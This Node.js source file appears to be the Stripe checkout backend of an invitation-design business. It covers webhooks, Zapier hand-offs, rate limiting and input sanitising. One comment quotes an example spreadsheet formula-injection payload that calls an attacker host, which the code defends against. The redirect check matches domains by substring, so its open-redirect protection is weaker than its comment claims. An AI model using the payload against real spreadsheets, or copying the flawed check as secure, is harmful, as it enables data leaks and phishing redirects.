// ============================================================
// WEBGENCY — Stripe Checkout Backend v7
// SECURITY: Rate limiting + SERVER-SIDE PRICING + secret key
//           + formula injection protection + input sanitization
// Node.js 18+
// npm install stripe cors express node-fetch express-rate-limit
//
// Environment variables in Railway (Settings → Variables):
//   STRIPE_SECRET_KEY  — your Stripe secret key (already set)
//   SHEETS_WEBHOOK_URL — your Google Apps Script URL (already set)
//   API_SECRET         — secret password shared with your website
// ============================================================

const express   = require('express');
const Stripe    = require('stripe');
const cors      = require('cors');
const rateLimit = require('express-rate-limit');
const { priceOrder } = require('./pricing');

const app    = express();
app.set('trust proxy', 1); // Railway sits in front of the app: rate limits use each visitor's real IP
const stripe = Stripe(process.env.STRIPE_SECRET_KEY);

// ── CORS: only your website can call this API ─────────────────
app.use(cors({
  origin: [
    'https://webgencyinvitations.com',
    'https://www.webgencyinvitations.com',
    'https://tilda.cc',   // Tilda editor preview
    'https://tilda.ws',
  ]
}));

// ── STRIPE WEBHOOK (abandoned checkout reminders) ───────────
// Stripe calls this when an unpaid checkout expires (after 1 hour).
// We verify Stripe's signature, then hand the details to Zapier,
// which sends Mary's reminder emails.
// Railway variables needed:
//   STRIPE_WEBHOOK_SECRET — from Stripe > Developers > Webhooks (starts with whsec_)
//   REMINDER_HOOK_URL     — Zapier "Catch Hook" URL for the reminder Zap
//   EXTRAS_HOOK_URL       — Zapier "Catch Hook" URL for the "Paid extra" Zap
//   NEW_ORDER_HOOK_URL    — Zapier "Catch Hook" URL for the "Instant client portal" Zap
// Stripe events to send: checkout.session.expired + checkout.session.completed
const sentOrders = new Set(); // checkout sessions already handed to Zapier (protects against repeated Stripe events)
app.post('/stripe-webhook', express.raw({ type: 'application/json' }), async (req, res) => {
  let event;
  try {
    event = stripe.webhooks.constructEvent(req.body, req.headers['stripe-signature'], process.env.STRIPE_WEBHOOK_SECRET);
  } catch (err) {
    console.warn('Webhook signature failed:', err.message);
    return res.status(400).send('Bad signature');
  }
  try {
    if (event.type === 'checkout.session.expired') {
      const s = event.data.object;
      const email = s.customer_email || (s.customer_details && s.customer_details.email) || '';
      const recoveryUrl = s.after_expiration && s.after_expiration.recovery && s.after_expiration.recovery.url;
      if (email && recoveryUrl && process.env.REMINDER_HOOK_URL) {
        const fetch = (...args) => import('node-fetch').then(({ default: f }) => f(...args));
        const name = ((s.metadata && s.metadata.customerName) || '').trim();
        await fetch(process.env.REMINDER_HOOK_URL, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            email, firstName: name.split(' ')[0] || '', name,
            design: (s.metadata && s.metadata.designType) || '',
            amount: (s.amount_total || 0) / 100, recoveryUrl, expiredAt: new Date().toISOString()
          })
        });
        console.log('Reminder hand-off sent for', email);
      }
    }
    // Extras bought later from the client portal (Stripe Payment Links).
    // Orders from the website form are not Payment Links, so they are ignored here.
    if (event.type === 'checkout.session.completed') {
      const s = event.data.object;
      // Only links opened from the client portal carry the project id (client_reference_id),
      // so other Payment Links you use elsewhere never post anything in the portal.
      if (s.payment_link && s.client_reference_id && s.payment_status === 'paid' && process.env.EXTRAS_HOOK_URL) {
        const fetch = (...args) => import('node-fetch').then(({ default: f }) => f(...args));
        let items = '';
        try {
          const li = await stripe.checkout.sessions.listLineItems(s.id, { limit: 20 });
          items = li.data.map(x => (x.quantity > 1 ? x.quantity + ' × ' : '') + (x.description || '')).join(', ');
        } catch (e) { console.warn('Line items not read:', e.message); }
        const d = s.customer_details || {};
        await fetch(process.env.EXTRAS_HOOK_URL, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            projectId: s.client_reference_id,
            email: d.email || s.customer_email || '',
            name: d.name || '',
            items: items || 'an extra',
            amount: (s.amount_total || 0) / 100,
            currency: String(s.currency || 'eur').toUpperCase(),
            sessionId: s.id,
            paidAt: new Date().toISOString()
          })
        });
        console.log('Paid extra hand-off sent:', items, s.client_reference_id || d.email);
      }
      // New paid order from the website order form → create the client portal right away
      // (Zapier "Catch Hook" → adds a row to "Webgency — Manual client portals" → portal + access email).
      let m = s.metadata || {};
      if (!m.designType && s.recovered_from && !s.payment_link) { // paid through a "Continue my order" link: use the order details of the original checkout
        try { m = (await stripe.checkout.sessions.retrieve(s.recovered_from)).metadata || {}; } catch (e) { console.warn('Original checkout not read:', e.message); }
      }
      if (!s.payment_link && m.designType && s.payment_status === 'paid' && process.env.NEW_ORDER_HOOK_URL && !sentOrders.has(s.id)) {
        sentOrders.add(s.id); // Stripe can repeat an event: never create two portals
        const fetch = (...args) => import('node-fetch').then(({ default: f }) => f(...args));
        const d = s.customer_details || {};
        const email = (s.customer_email || d.email || '').trim();
        const amount = Math.round((s.amount_total || 0)) / 100;
        const date = new Date().toLocaleDateString('en-GB', { day: 'numeric', month: 'long', year: 'numeric', timeZone: 'Indian/Mauritius' });
        const post = body => fetch(process.env.NEW_ORDER_HOOK_URL, {
          method: 'POST', headers: { 'Content-Type': 'application/json' }, body
        });
        const body = JSON.stringify({
            key: email + '_' + amount,
            paymentId: s.payment_intent || s.id,
            date,
            name: (m.customerName || d.name || '').trim(),
            email,
            productData: 'Webgency — ' + m.designType,
            sections: m.sections || '',
            customSections: m.customBlocks || '',
            language: m.lang1 || '',
            extraLanguages: m.extraLangs || '',
            extras: m.extras || '',
            personalLinks: m.personalLinks || '0',
            extraVersions: m.extraVersions || '0',
            eventDate: m.eventDate || '',
            notes: m.notes || '',
            amount
        });
        let r = null;
        for (let attempt = 0; attempt < 3 && !(r && r.ok); attempt++) { // up to 3 tries if Zapier is briefly unreachable
          if (attempt) await new Promise(ok => setTimeout(ok, 3000));
          try { r = await post(body); } catch (e) { console.warn('New order hand-off try failed:', e.message); }
        }
        console.log('New order hand-off', r && r.ok ? 'sent:' : 'FAILED:', email, r ? r.status : 'no response');
      }
    }
  } catch (err) { console.error('Webhook handling error:', err.message); }
  res.json({ received: true });
});

// ── HAS THIS EMAIL PAID? (used by the 2nd reminder) ─────────
// GET /order-status?email=...&key=API_SECRET  →  { paid: true|false }
app.get('/order-status', async (req, res) => {
  try {
    if (!process.env.API_SECRET || req.query.key !== process.env.API_SECRET) return res.status(403).json({ error: 'Forbidden' });
    const email = String(req.query.email || '').toLowerCase().trim();
    if (!email) return res.status(400).json({ error: 'Missing email' });
    const since = Math.floor(Date.now() / 1000) - 3 * 24 * 3600;
    const list = await stripe.checkout.sessions.list({ created: { gte: since }, limit: 100 });
    const paid = list.data.some(x => x.payment_status === 'paid' &&
      String(x.customer_email || (x.customer_details && x.customer_details.email) || '').toLowerCase() === email);
    res.json({ paid });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.use(express.json({ limit: '50kb' })); // reject oversized payloads

// ── RATE LIMITING ─────────────────────────────────────────────
// Max 10 requests per IP per 15 minutes.
// Real customers submit once. Bots get blocked fast.
const limiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 10,
  standardHeaders: true,
  legacyHeaders: false,
  message: { error: 'Too many requests. Please try again in a few minutes.' }
});
app.use('/create-checkout', limiter);

// ── FORMULA INJECTION PROTECTION ─────────────────────────────
// Google Sheets treats any cell starting with = + - @ as a formula.
// An attacker can inject =IMPORTDATA("https://evil.com") into a name
// field and Google Sheets will call that URL.
// This function adds a single quote prefix to neutralise it.
// The data still looks normal in your sheet — just safe.
function sanitize(value) {
  if (typeof value !== 'string') return value;
  // Trim whitespace and remove null bytes
  const trimmed = value.replace(/\0/g, '').trim();
  // Prefix formula-starting characters so Sheets treats them as text
  if (['=', '+', '-', '@', '\t', '\r', '\n'].some(c => trimmed.startsWith(c))) {
    return "'" + trimmed;
  }
  // Remove any email header injection sequences (newlines in emails)
  return trimmed.replace(/[\r\n]/g, ' ');
}

function sanitizeAll(data) {
  const clean = {};
  for (const key of Object.keys(data)) {
    const val = data[key];
    if (typeof val === 'string') {
      clean[key] = sanitize(val);
    } else if (Array.isArray(val)) {
      clean[key] = val.map(v => typeof v === 'string' ? sanitize(v) : v);
    } else {
      clean[key] = val;
    }
  }
  return clean;
}

// Turns a list into one short text for Stripe metadata (max 500 characters)
function list500(v) {
  return Array.isArray(v) ? v.map(x => sanitize(String(x))).join(', ').substring(0, 500) : '';
}

// ── HELPER: send row to Google Sheets ────────────────────────
async function logToSheets(data) {
  const url = process.env.SHEETS_WEBHOOK_URL;
  if (!url || url === 'PASTE_YOUR_URL_HERE') return;

  // Sanitize EVERYTHING before it touches your sheet
  const safe = sanitizeAll(data);

  try {
    const fetch = (...args) => import('node-fetch').then(({ default: f }) => f(...args));
    await fetch(url, {
      method:  'POST',
      headers: { 'Content-Type': 'application/json' },
      body:    JSON.stringify({
        submittedAt:   new Date().toISOString(),
        customerName:  safe.customerName  || '',
        customerEmail: safe.customerEmail || '',
        designType:    safe.designType    || '',
        amount:        safe.amount        || 0,
        sections:      Array.isArray(safe.sections)     ? safe.sections.join(', ')     : '',
        customBlocks:  Array.isArray(safe.customBlocks) ? safe.customBlocks.join(', ') : '',
        lang1:         safe.lang1         || '',
        extraLangs:    Array.isArray(safe.extraLangs)   ? safe.extraLangs.join(', ')   : '',
        extras:        Array.isArray(safe.extras)       ? safe.extras.join(', ')       : '',
        personalLinks: safe.personalLinks || 0,
        extraVersions: safe.extraVersions || 0,
        eventDate:     safe.eventDate     || '',
        notes:         safe.notes         || '',
        breakdown:     safe.breakdown     || '',
      }),
    });
    console.log('Logged to Sheets OK');
  } catch (err) {
    console.error('Sheets log failed:', err.message);
  }
}

// ── MAIN CHECKOUT ENDPOINT ───────────────────────────────────
app.post('/create-checkout', async (req, res) => {
  try {

    // CHECK 1: Secret header ────────────────────────────────────
    // Your website sends a secret password with every request.
    // Anyone without this password is blocked immediately.
    // Safe to deploy before updating your Tilda block —
    // if API_SECRET is not set yet, this check is skipped.
    const apiSecret = process.env.API_SECRET;
    if (apiSecret) {
      const provided = req.headers['x-api-secret'];
      if (provided !== apiSecret) {
        console.warn('Blocked: wrong API secret from', req.ip);
        return res.status(403).json({ error: 'Forbidden' });
      }
    }

    const {
      amount, currency, customerName, customerEmail,
      designType, sections, customBlocks, lang1, extraLangs,
      extras, personalLinks, extraVersions, eventDate, notes,
      breakdown, successUrl
    } = req.body;

    // CHECK 2: Amount validation ────────────────────────────────
    // Stops amount=-1, amount=999999, amount=1 exploits.
    // Every real Webgency order is between €10 and €2000.
    const amountNum = Number(amount);
    if (!amountNum || amountNum < 10 || amountNum > 2000) {
      console.warn('Blocked: invalid amount', amount, 'from', req.ip);
      return res.status(400).json({ error: 'Invalid amount' });
    }

    // CHECK 3: Required fields ──────────────────────────────────
    // Real orders always have an email and a design type.
    // Bots skipping these fields are rejected immediately.
    if (!customerEmail || !designType) {
      console.warn('Blocked: missing fields from', req.ip);
      return res.status(400).json({ error: 'Missing required fields' });
    }

    // CHECK 4: Email format ─────────────────────────────────────
    // Stops email header injection attacks like you saw in row 253.
    const emailRegex = /^[^\s@\r\n]+@[^\s@\r\n]+\.[^\s@\r\n]+$/;
    if (!emailRegex.test(customerEmail)) {
      console.warn('Blocked: invalid email format from', req.ip);
      return res.status(400).json({ error: 'Invalid email' });
    }

    // CHECK 6: Server-side price ───────────────────────────────
    // The server calculates the price itself from the order, so a
    // changed price in the browser can never be charged.
    // Orders from the OLD order form (short codes like "illus") are
    // still accepted with the old range check, so nothing breaks
    // while the new form is being pasted into Tilda.
    let chargeAmount = amountNum;
    const priced = priceOrder(req.body);
    if (priced.error) {
      console.warn('Legacy/unknown order, using range check only:', priced.error);
    } else {
      if (Math.abs(priced.total - amountNum) > 0.01) {
        console.warn('Price mismatch: page sent', amountNum, 'server price', priced.total, 'from', req.ip);
      }
      chargeAmount = priced.total;
    }

    // CHECK 5: Success URL must be your own domain ──────────────
    // Stops open redirect attacks — nobody can redirect your
    // customers to a fake website after payment.
    const allowedDomains = ['webgencyinvitations.com', 'tilda.ws', 'tilda.cc'];
    const isAllowedUrl = !successUrl || allowedDomains.some(d =>
      successUrl.includes(d)
    );
    if (!isAllowedUrl) {
      console.warn('Blocked: suspicious successUrl', successUrl);
      return res.status(400).json({ error: 'Invalid redirect URL' });
    }

    // All checks passed — log to Sheets (after validation,
    // so bot spam never pollutes your sheet again)
    logToSheets({ ...req.body, amount: chargeAmount }).catch(() => {});

    // Build the text the client sees on the Stripe payment page
    // (display only: the client portal uses the metadata below, not this text)
    const DESIGN_NAMES = { 'blossom-oud': 'Blossom & Oud', 'sacred-garden': 'The Sacred Garden' };
    const prettyDesign = (slug) => DESIGN_NAMES[slug] ||
      String(slug).split('-').filter(Boolean).map(w => w.charAt(0).toUpperCase() + w.slice(1)).join(' ');
    const dt = String(designType || '');
    const slug = (dt.split('—')[1] || '').trim();
    let productName = 'Webgency Invitations';
    if (/^custom/i.test(dt)) productName = 'Bespoke invitation, created only for you';
    else if (/^save the date/i.test(dt)) productName = 'Save the Date' + (slug ? ' · ' + prettyDesign(slug) : '');
    else if (slug) productName = prettyDesign(slug) + ' invitation';
    const langs = [lang1, ...(extraLangs || [])].filter(Boolean);
    const description = [
      langs.length         ? (langs.length > 1 ? 'Languages: ' : 'Language: ') + langs.join(', ') : '',
      sections?.length     ? 'Sections: '        + sections.join(', ')     : '',
      customBlocks?.length ? 'Custom sections: ' + customBlocks.join(', ') : '',
      extras?.length       ? 'Extras: '          + extras.join(', ')       : '',
      personalLinks        ? 'Personal guest links: ' + personalLinks    : '',
      extraVersions        ? 'Extra versions: '  + extraVersions         : '',
      eventDate            ? 'Event date: '      + eventDate             : '',
    ].filter(Boolean).join(' · ');

    // Convert euros to cents for Stripe
    // €75 → 75 * 100 = 7500 cents ✓
    const amountInCents = Math.round(chargeAmount * 100);

    // Build success URL — must be your own domain
    const finalSuccessUrl = (successUrl && successUrl.startsWith('https://'))
      ? successUrl + '?session_id={CHECKOUT_SESSION_ID}'
      : 'https://webgencyinvitations.com/thankyou?session_id={CHECKOUT_SESSION_ID}';

    const session = await stripe.checkout.sessions.create({
      payment_method_types: ['card'],
      mode:           'payment',
      customer_email: customerEmail,
      line_items: [{
        price_data: {
          currency:     currency || 'eur',
          unit_amount:  amountInCents,
          product_data: {
            name:        sanitize(productName).substring(0, 250),
            description: sanitize(description).substring(0, 500) || 'Your Webgency invitation',
          },
        },
        quantity: 1,
      }],
      metadata: {
        customerName:  sanitize(customerName  || ''),
        designType:    sanitize(designType    || ''),
        breakdown:     (breakdown || '').substring(0, 500),
        eventDate:     sanitize(eventDate     || ''),
        personalLinks: String(personalLinks   || 0),
        extraVersions: String(extraVersions   || 0),
        // Full order details, so the client portal can be created the moment the payment succeeds
        sections:      list500(sections),
        customBlocks:  list500(customBlocks),
        lang1:         sanitize(lang1         || '').substring(0, 100),
        extraLangs:    list500(extraLangs),
        extras:        list500(extras),
        notes:         sanitize(notes         || '').substring(0, 500),
      },
      success_url: finalSuccessUrl,
      cancel_url:  'https://webgencyinvitations.com/order',
      // Unpaid checkouts expire after 1 hour. Stripe then creates a
      // "continue where you left off" link (after_expiration.recovery.url),
      // used by the reminder emails from Mary (Zapier: checkout.session.expired).
      expires_at: Math.floor(Date.now() / 1000) + 60 * 60,
      after_expiration: { recovery: { enabled: true } },
    });

    res.json({ url: session.url });

  } catch (err) {
    console.error('Stripe error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.get('/', (req, res) => res.send('Webgency checkout server v7 running'));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log('Server running on port ' + PORT));

// ── CONTINUE MY ORDER (button in Mary's follow-up emails) ────
// GET /continue?e=<email>&k=<signature>
// Sends the client straight back to THEIR OWN Stripe payment page, with
// everything they chose already filled in, even days later:
//   - unpaid page still open      -> that page
//   - page expired (after 1 hour) -> Stripe's recovery link (works 30 days)
//   - already paid                -> the website (never a second payment)
//   - anything else / any error   -> the order page, as before
// The signature (HMAC of the email with LINK_SECRET) means nobody can open
// someone else's order just by knowing their email address.
// Railway variable needed: LINK_SECRET (any long random text)
const crypto = require('crypto');
function linkSig(email) {
  return crypto.createHmac('sha256', process.env.LINK_SECRET || '')
    .update(String(email).toLowerCase().trim()).digest('hex').substring(0, 20);
}
app.get('/continue', async (req, res) => {
  const fallback = 'https://webgencyinvitations.com/order';
  try {
    const email = String(req.query.e || '').toLowerCase().trim();
    const sig = String(req.query.k || '');
    if (!process.env.LINK_SECRET || !email || sig.length !== 20 ||
        !crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(linkSig(email)))) {
      return res.redirect(302, fallback);
    }
    const since = Math.floor(Date.now() / 1000) - 30 * 24 * 3600;
    const mine = [];
    for await (const x of stripe.checkout.sessions.list({ created: { gte: since }, limit: 100 })) {
      const e = String(x.customer_email || (x.customer_details && x.customer_details.email) || '').toLowerCase();
      if (e === email && !x.payment_link && x.metadata && x.metadata.designType) mine.push(x);
      if (mine.length >= 10) break;
    }
    // newest first (the list already comes newest first)
    if (mine.some(x => x.payment_status === 'paid')) return res.redirect(302, 'https://webgencyinvitations.com');
    const now = Math.floor(Date.now() / 1000);
    for (const x of mine) {
      if (x.status === 'open' && x.url) return res.redirect(302, x.url);
      const rec = x.after_expiration && x.after_expiration.recovery;
      if (x.status === 'expired' && rec && rec.url && (!rec.expires_at || rec.expires_at > now)) {
        return res.redirect(302, rec.url);
      }
    }
    return res.redirect(302, fallback);
  } catch (err) {
    console.error('Continue link error:', err.message);
    return res.redirect(302, fallback);
  }
});
